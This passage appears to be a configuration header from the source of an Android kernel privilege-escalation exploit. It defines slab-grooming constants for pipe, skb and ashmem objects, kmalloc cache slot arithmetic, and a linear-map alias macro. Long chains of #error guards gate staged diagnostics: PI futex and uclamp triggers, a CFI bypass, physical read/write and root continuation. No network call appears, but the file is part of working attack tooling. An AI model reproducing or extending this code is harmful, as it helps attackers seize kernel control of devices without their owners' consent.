      !RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL && \
      !(RMG_DIAG_PIPE_PHYSRW_ONLY && RMG_DIAG_PIPE_RECLAIM_TRACE && \
        !RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION)) || \
     RMG_DIAG_PIPE_CACHE_RECHECK_INTERVAL_SLABS <= 0 || \
     RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS <= 0 || \
     RMG_DIAG_PIPE_CACHE_RECHECK_CYCLES <= 0 || \
     PIPE_RECLAIM_SLABS < RMG_DIAG_PIPE_CACHE_RECHECK_MIN_SLABS)
#error "pipe-cache rechecks require durable tracing, a guarded proof-only, cache-only trace, or explicit root-continuation path, and a reclaim cap at least as large as the minimum batch count"
#endif
#if defined(RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY) && \
    RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || !RMG_DIAG_PIPE_AFTER_CFI || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "post-CFI pipe-correlation-only requires CFI/uclamp guards, durable logs, and no physical-RW continuation"
#endif
#if RMG_DIAG_PIPE_READONLY_PROOF_AFTER_CORRELATION && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_CFI_ONLY) || !RMG_DIAG_CFI_ONLY || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || !RMG_DIAG_PIPE_AFTER_CFI || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_PHYSRW_PROOF_AFTER_CORRELATION || \
     RMG_DIAG_PIPE_RECLAIM_AFTER_CFI_ONLY || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     !RMG_DIAG_CFI_FOPS_PREWRITE_READBACK || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "post-CFI pipe read-only proof requires the guarded CFI route, prewrite readback, durable logs, and no target-write/root continuation"
#endif

#if defined(RMG_DIAG_FDSET_PREFLIGHT_ONLY) && \
    RMG_DIAG_FDSET_PREFLIGHT_ONLY && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
      RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE) || \
     (defined(RMG_DIAG_CONTROLLED_MM) && RMG_DIAG_CONTROLLED_MM) || \
     (defined(RMG_DIAG_CONTROLLED_RECLAIM_ONLY) && \
      RMG_DIAG_CONTROLLED_RECLAIM_ONLY) || \
     (defined(RMG_DIAG_PIPE_HANDOFF) && RMG_DIAG_PIPE_HANDOFF) || \
     (defined(RMG_DIAG_LOAD_ONLY) && RMG_DIAG_LOAD_ONLY))
#error "FD-set preflight requires an app payload, PI-probe stop, durable logs, and no later trigger"
#endif

#define KERNEL_PAGE_SETUP_ATTEMPTS 6
#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS 2
#define FOPS_KERNEL_PAGE_SETUP_ATTEMPTS 6
#else
#define SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS 12
#define FOPS_KERNEL_PAGE_SETUP_ATTEMPTS 72
#endif
#ifndef SKB_DATA_DELTA
#define SKB_DATA_DELTA (-0xe80LL)
#endif

#define ASHMEM_NAME_LEN 256
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#define ASHMEM_GET_NAME _IOR(__ASHMEMIOC, 2, char[ASHMEM_NAME_LEN])
#define ASHMEM_SET_SIZE _IOW(__ASHMEMIOC, 3, size_t)

#ifndef MM_STRUCT_SZ
#define MM_STRUCT_SZ 0x500
#endif
#ifndef MM_ORDER
#define MM_ORDER 3
#endif
#define MM_PARTIALS 5
#ifndef CORE
#define CORE 0
#endif
#define KSNITCH_COLLISIONS 4

#define ORDER3_SIZE (PAGE_SIZE << MM_ORDER)
#define PIPE_CANDIDATE_PAGES 8
#define SKB_SEND_SIZE (ORDER3_SIZE * 2)
#ifndef SKB_RECLAIM_SENDS
#define SKB_RECLAIM_SENDS 4
#endif
#define APP_SLIDE_RECLAIM_SENDS 16
#define FOPS_TABLE_OFF FOPS_OFF
#define SKB_FRAG_BIAS 0

#define FAKE_TASK_PRIO 120
#ifndef FAKE_WAITER_PRIO
#define FAKE_WAITER_PRIO 130
#endif
#ifndef SLIDE_FAKE_WAITER_PRIO
#define SLIDE_FAKE_WAITER_PRIO FAKE_WAITER_PRIO
#endif
#define ASHMEM_NAME_PREFIX_LEN 11
#define ASHMEM_PREFIX_COUNT 0x6d6873612f766564ULL

#define KMALLOC_SHIFT_HIGH (PAGE_SHIFT + 1)
#define KMALLOC_BUCKETS (KMALLOC_SHIFT_HIGH + 1)
#define KMALLOC_NORMAL_TYPE 0
#ifndef KMALLOC_CGROUP_TYPE
#define KMALLOC_CGROUP_TYPE 2
#endif
#ifndef KMALLOC_PIPE_INDEX
#define KMALLOC_PIPE_INDEX 11
#endif
#ifndef KMALLOC_CACHE_TYPES
#define KMALLOC_CACHE_TYPES 4
#endif
#define KMALLOC_CACHE_SLOTS (KMALLOC_CACHE_TYPES * KMALLOC_BUCKETS)
#define KMALLOC_CACHE_SLOT(type, index) \
  (KMALLOC_CACHES + ((type) * KMALLOC_BUCKETS + (index)) * 8)
#define KMALLOC_CGROUP_PIPE_SLOT \
  KMALLOC_CACHE_SLOT(KMALLOC_CGROUP_TYPE, KMALLOC_PIPE_INDEX)
#ifndef KMALLOC_PIPE_OBJ_SIZE
#define KMALLOC_PIPE_OBJ_SIZE 0x800
#endif

#define DIRECT_MAP_PAGES ((DIRECT_MAP_END - DIRECT_MAP_BASE) >> PAGE_SHIFT)
#define VMEMMAP_END (VMEMMAP_START + DIRECT_MAP_PAGES * STRUCT_PAGE_SIZE)

#define PIPE_OBJECT_SIZE KMALLOC_PIPE_OBJ_SIZE
#define PIPE_SCAN_CHUNK 0x400
#ifndef PIPE_OBJS_PER_SLAB
#define PIPE_OBJS_PER_SLAB 16
#endif
#define PIPE_SLAB_SIZE (PIPE_OBJECT_SIZE * PIPE_OBJS_PER_SLAB)
#define PIPE_MIN_PARTIAL 5
#ifndef PIPE_CPU_PARTIAL
#define PIPE_CPU_PARTIAL 2
#endif
#ifndef PIPE_DRAIN_SLABS
#define PIPE_DRAIN_SLABS 15
#endif
#ifndef PIPE_RECLAIM_SLABS
#define PIPE_RECLAIM_SLABS 15
#endif
#define PIPE_PARTIAL_GROUPS \
  ((PIPE_MIN_PARTIAL + PIPE_CPU_PARTIAL - 1) / PIPE_CPU_PARTIAL)
#define PIPE_N_SLABS (PIPE_PARTIAL_GROUPS * PIPE_CPU_PARTIAL)
#define PIPE_C_SLABS PIPE_CPU_PARTIAL
#define PIPE_E_SLABS 2
#define PIPE_N_COUNT (PIPE_N_SLABS * PIPE_OBJS_PER_SLAB)
#define PIPE_C_COUNT (PIPE_C_SLABS * PIPE_OBJS_PER_SLAB)
#define PIPE_E_COUNT (PIPE_E_SLABS * PIPE_OBJS_PER_SLAB)
#define PIPE_DRAIN (PIPE_OBJS_PER_SLAB * PIPE_DRAIN_SLABS)
#define PIPE_RECLAIM (PIPE_OBJS_PER_SLAB * PIPE_RECLAIM_SLABS)
#ifndef PIPE_MAX_ATTEMPTS
#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define PIPE_MAX_ATTEMPTS 1
#else
#define PIPE_MAX_ATTEMPTS 12
#endif
#endif

#define P0_KERNEL_PHYS_DELTA (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET)
/* Keep in sync with p0_data_alias() in util.c: the linear map alias is
 * PAGE_OFFSET + FULL physical address (the DRAM base is INSIDE the phys
 * term; P0_PAGE_OFFSET alone does not include it on r9q). */
#define P0_DATA_ALIAS_CONST(image_addr) \
  (P0_PAGE_OFFSET | ((image_addr) - KIMAGE_TEXT_BASE + P0_KERNEL_PHYS_LOAD))

#define CONSUMER_CORE (CORE + 1)
#ifndef RMG_DIAG_COW_STRICT_PLACEMENT
#define RMG_DIAG_COW_STRICT_PLACEMENT 0
#endif
#ifndef RMG_DIAG_PI_STRICT_PLACEMENT
#define RMG_DIAG_PI_STRICT_PLACEMENT 0
#endif
#ifndef RMG_DIAG_PI_DYNAMIC_BIG_ROLES
#define RMG_DIAG_PI_DYNAMIC_BIG_ROLES 0
#endif
#ifndef RMG_DIAG_PI_ALLOW_ROLE_MASK_RESTORE_DRIFT
#define RMG_DIAG_PI_ALLOW_ROLE_MASK_RESTORE_DRIFT 0
#endif
#ifndef RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5
#define RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5 0
#endif
#ifndef RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS
#define RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS 0
#endif
#ifndef RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER
#define RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_BEFORE_TRIGGER 0
#endif
#ifndef RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS
#define RMG_DIAG_PI_POST_RECLAIM_ROLE_WAIT_MS 0
#endif
#ifndef RMG_DIAG_COW_DYNAMIC_BIG_ROLES
#define RMG_DIAG_COW_DYNAMIC_BIG_ROLES 0
#endif
#ifndef RMG_DIAG_COW_REQUIRE_CPUS_67
#define RMG_DIAG_COW_REQUIRE_CPUS_67 0
#endif
#ifndef RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT
#define RMG_DIAG_COW_ROLE_AWARE_PREFLIGHT 0
#endif
#ifndef RMG_PI_DYNAMIC_ROLE_PLACEMENT
#define RMG_PI_DYNAMIC_ROLE_PLACEMENT 0
#endif
#ifndef RMG_DIAG_PI_WAITER_PIN_EXACT
#define RMG_DIAG_PI_WAITER_PIN_EXACT 0
#endif
#ifndef RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
#define RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER 0
#endif
#ifndef RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
#define RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER 0
#endif
#ifndef RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
#define RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES 0
#endif
#ifndef RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT
#define RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT 0
#endif
#ifndef RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
#define RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE 0
#endif
#ifndef RMG_DIAG_PI_CONTROLLER_TRACE
#define RMG_DIAG_PI_CONTROLLER_TRACE 0
#endif
#ifndef RMG_DIAG_PI_PRE_CMP_MASK_GATE
#define RMG_DIAG_PI_PRE_CMP_MASK_GATE 0
#endif
#if RMG_DIAG_PI_OWNER_NICE1 && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_UCLAMP_NICE_STEP) || \
     !RMG_DIAG_UCLAMP_NICE_STEP || \
     !RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     !defined(RMG_DIAG_CFI_ONLY) || RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI) || RMG_DIAG_PIPE_AFTER_CFI || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     !defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "PI owner nice diagnostic requires a single guarded PI/uclamp attempt with durable pre-CMP gating and all CFI/physical-RW/root continuations disabled"
#endif
#ifndef RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS
#define RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS 0
#endif
#ifndef RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES
#define RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES 0
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
extern int rmg_diag_pi_selected_passive_helper_cpu;
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
extern atomic_int route_consumer_role_cpu;
#endif
#ifndef RMG_DIAG_PI_CMP_CYCLE_TRACE
#define RMG_DIAG_PI_CMP_CYCLE_TRACE 0
#endif
#ifndef RMG_DIAG_PI_CMP_TIMING_TRACE
#define RMG_DIAG_PI_CMP_TIMING_TRACE 0
#endif
#ifndef RMG_PI_ROUTE_WAITER_CPU
#define RMG_PI_ROUTE_WAITER_CPU 0
#endif
#ifndef RMG_PI_ROUTE_HELPER_CPU
#define RMG_PI_ROUTE_HELPER_CPU 4
#endif
#ifndef RMG_PI_ROUTE_CONSUMER_CPU
#define RMG_PI_ROUTE_CONSUMER_CPU 5
#endif
#if RMG_DIAG_COW_STRICT_PLACEMENT && RMG_DIAG_PI_STRICT_PLACEMENT
#error "select only one strict placement diagnostic"
#endif
#if RMG_DIAG_PI_WAITER_PIN_EXACT && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_SIZE_PROBE) || \
     !RMG_DIAG_FOPS_READBACK_SIZE_PROBE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
     !defined(RMG_DIAG_CFI_ONLY) || RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI) || RMG_DIAG_PIPE_AFTER_CFI || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || RMG_DIAG_PIPE_PHYSRW_ONLY || \
     !defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE))
#error "exact waiter pin is restricted to the durable, stop-before-CFI size-readback diagnostic"
#endif
#if RMG_DIAG_PI_PRE_CMP_MASK_GATE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !RMG_DIAG_PI_WAITER_PIN_EXACT || \
     (!RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER && \
      (!defined(RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU) || \
       RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU != 5)) || \
     (RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER && \
      defined(RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU) && \
      RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU >= 0 && \
      RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU != 5 && \
      RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU != 6) || \
     !defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) || \
     (RMG_DIAG_PASSIVE_COW_HELPER_CORE != 4 && \
      RMG_DIAG_PASSIVE_COW_HELPER_CORE != 6) || \
     (RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER \
          ? !RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES \
          : !RMG_DIAG_COW_CORE_CTL_REQUIRE_MASKS) || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     (defined(RMG_DIAG_PIPE_AFTER_CFI) && RMG_DIAG_PIPE_AFTER_CFI) || \
     (defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) && \
      RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE))
#error "pre-CMP gating requires a bounded PI readback diagnostic with matching placement and core_ctl guards"
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER && \
    (!RMG_DIAG_PI_PRE_CMP_MASK_GATE || !RMG_DIAG_PI_WAITER_PIN_EXACT || \
     !RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES)
#error "dynamic route waiter selection requires the role-aware pre-CMP and per-sample gates"
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER && \
    (!RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER)
#error "dynamic route helper selection requires the paired waiter and role gates"
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES && \
    (!RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER || \
     !RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !RMG_DIAG_COW_CORE_CTL_REQUIRE_ROLES || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER || \
     !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
     !RMG_DIAG_COW_CONSUMER_AFFINITY || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     RMG_DIAG_PI_STRICT_PLACEMENT || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
     RMG_DIAG_CFI_ONLY || RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     RMG_DIAG_PIPE_AFTER_CFI || RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "dynamic route roles require a single guarded pre-CMP diagnostic with all later exploit stages disabled"
#endif
#if RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT && \
    (!RMG_DIAG_PI_STRICT_PLACEMENT || !RMG_DIAG_PI_DYNAMIC_BIG_ROLES || \
     RMG_PI_DYNAMIC_ROLE_PLACEMENT || RMG_DIAG_PI_WAITER_PIN_EXACT || \
     RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER || \
     RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER || \
     RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_CFI_ONLY) || RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI) || RMG_DIAG_PIPE_AFTER_CFI || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     !defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     !defined(RMG_DIAG_PASSIVE_COW_OBSERVER) || \
     !RMG_DIAG_PASSIVE_COW_OBSERVER || \
     !defined(RMG_DIAG_COW_CONSUMER_AFFINITY) || \
     !RMG_DIAG_COW_CONSUMER_AFFINITY)
#error "strict adaptive roles require the bounded one-route diagnostic with dynamic PI roles, exact affinity checks, and all later exploit stages disabled"
#endif
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_FUTEX_CALL_TRACE) || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     !defined(RMG_DIAG_CFI_ONLY) || RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI) || RMG_DIAG_PIPE_AFTER_CFI || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || \
     !defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL)
#error "thread lifecycle tracing requires one durable strict-role PI diagnostic with all later exploit stages disabled"
#endif
#if RMG_DIAG_PI_CONTROLLER_TRACE && \
    (!RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG)
#error "controller tracing requires durable PI thread lifecycle tracing"
#endif
#if RMG_DIAG_PI_CMP_CYCLE_TRACE && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     (defined(RMG_DIAG_PIPE_AFTER_CFI) && RMG_DIAG_PIPE_AFTER_CFI) || \
     (defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) && \
      RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_PHYSRW_ONLY || RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     (defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE))
#error "PI cycle tracing is restricted to the bounded stop-before-CFI diagnostic"
#endif
#if RMG_DIAG_PI_CMP_TIMING_TRACE && !RMG_DIAG_PI_CMP_CYCLE_TRACE
#error "PI CMP timing tracing requires the guarded PI cycle trace"
#endif
#if RMG_DIAG_PI_DYNAMIC_BIG_ROLES && !RMG_DIAG_PI_STRICT_PLACEMENT
#error "dynamic PI roles require strict PI placement checks"
#endif
#if RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5 && \
    (!defined(APP_PAYLOAD) || !APP_PAYLOAD || \
     !RMG_DIAG_PI_DYNAMIC_BIG_ROLES || !RMG_DIAG_PI_STRICT_PLACEMENT || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_FOPS_READBACK_ONLY) || \
     !RMG_DIAG_FOPS_READBACK_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_URING_DELTA_FOPS_READBACK) || \
     !RMG_DIAG_URING_DELTA_FOPS_READBACK || RMG_PI_DYNAMIC_ROLE_PLACEMENT || \
     (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
     (defined(RMG_DIAG_PIPE_PHYSRW_ONLY) && RMG_DIAG_PIPE_PHYSRW_ONLY))
#error "exact PI 4/5 role requires the guarded ring-readback trigger diagnostic"
#endif
#if RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS < 0 || \
    RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS > 5000
#error "exact PI 4/5 preflight wait must be between 0 and 5000 ms"
#endif
#if RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5_WAIT_MS > 0 && \
    !RMG_DIAG_PI_REQUIRE_HELPER4_CONSUMER5
#error "exact PI 4/5 preflight wait requires the exact-role guard"
#endif
